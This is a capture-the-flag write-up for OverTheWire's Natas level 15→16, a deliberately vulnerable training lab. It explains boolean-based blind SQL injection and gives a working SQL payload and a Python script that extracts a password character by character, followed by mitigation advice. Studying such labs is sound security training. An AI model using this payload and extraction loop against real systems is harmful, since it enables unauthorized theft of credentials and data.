# Natas 15 → 16

- **Vulnerability:** Blind SQL Injection — Boolean-Based (CWE-89), OWASP A03:2021 Injection
- **Difficulty:** Hard
- **Tools:** Python, requests

## Description
The level page offers a form to check whether a given username exists. It only ever responds with "This user exists." or nothing meaningful otherwise — it never reveals any data directly.

## Analysis
The username field is concatenated into a SQL query on the server, similar to previous SQL injection levels, but this time the application's response gives no direct data back. It only confirms or denies whether a condition was true. This is a blind injection: the query's result cannot be read directly, but a true/false signal ("user exists" vs. not) can still be used to infer data one bit of information at a time, by asking the database a long series of true/false questions.

```sql
natas16" AND password LIKE BINARY "{password_so_far}{candidate_char}%
```

Since the comparison is case-sensitive (`BINARY`) and uses a trailing wildcard (`%`), each request asks: "does a user `natas16` exist whose password starts with the characters confirmed so far, plus this one candidate character?" A positive response confirms that character is correct, allowing the password to be reconstructed character by character.

## Exploitation
1. Log in with the credentials provided by OverTheWire (`natas15`) and open the level page to confirm it only reports whether a user exists.
2. Write a Python script that, for each position in the password, tries every candidate character (letters and digits) by sending a boolean-based payload as the `username` field via HTTP Basic Auth.
3. For each attempt, check the response for "This user exists." — if present, the candidate character is correct; append it to the known password and move to the next position.
4. Repeat until all 32 characters of the password are recovered.

```python
import requests
import string

url = "http://natas15.natas.labs.overthewire.org/"
auth = ("natas15", "[REDACTED]")
chars = string.ascii_letters + string.digits
password = ""

while len(password) < 32:
    for c in chars:
        payload = f'natas16" AND password LIKE BINARY "{password + c}%'
        res = requests.post(url, auth=auth, data={"username": payload})
        if "This user exists." in res.text:
            password += c
            print(f"[{len(password)}/32] {password}")
            break
```

## Screenshot
![Natas 15 Python script performing blind boolean-based SQL injection, auth password redacted](../assets/screenshots/natas15-16.png)

![Natas 15 terminal output recovering the password character by character, final full password redacted](../assets/screenshots/natas15-16-result.png)

## Root Cause & Mitigation
- **Cause:** User input was concatenated directly into a SQL query without parameterization. Even though the application never displayed query results directly, the mere presence or absence of a response leaked enough information to reconstruct sensitive data through repeated true/false queries.
- **Fix:** Never build SQL queries by concatenating user input, regardless of whether the application appears to expose data directly. Use parameterized queries / prepared statements so user input is always treated as data, never as query syntax. Apply rate limiting and anomaly detection on authentication endpoints to slow down or flag large numbers of automated requests, which blind injection attacks require.

## References
- [CWE-89: Improper Neutralization of Special Elements used in an SQL Command (SQL Injection)](https://cwe.mitre.org/data/definitions/89.html)
- [OWASP Top 10 A03:2021 Injection](https://owasp.org/Top10/A03_2021-Injection/)

---
[⬅ Previous](natas14-15.md) · [All levels](../README.md) · [Next ➡](natas16-17.md)
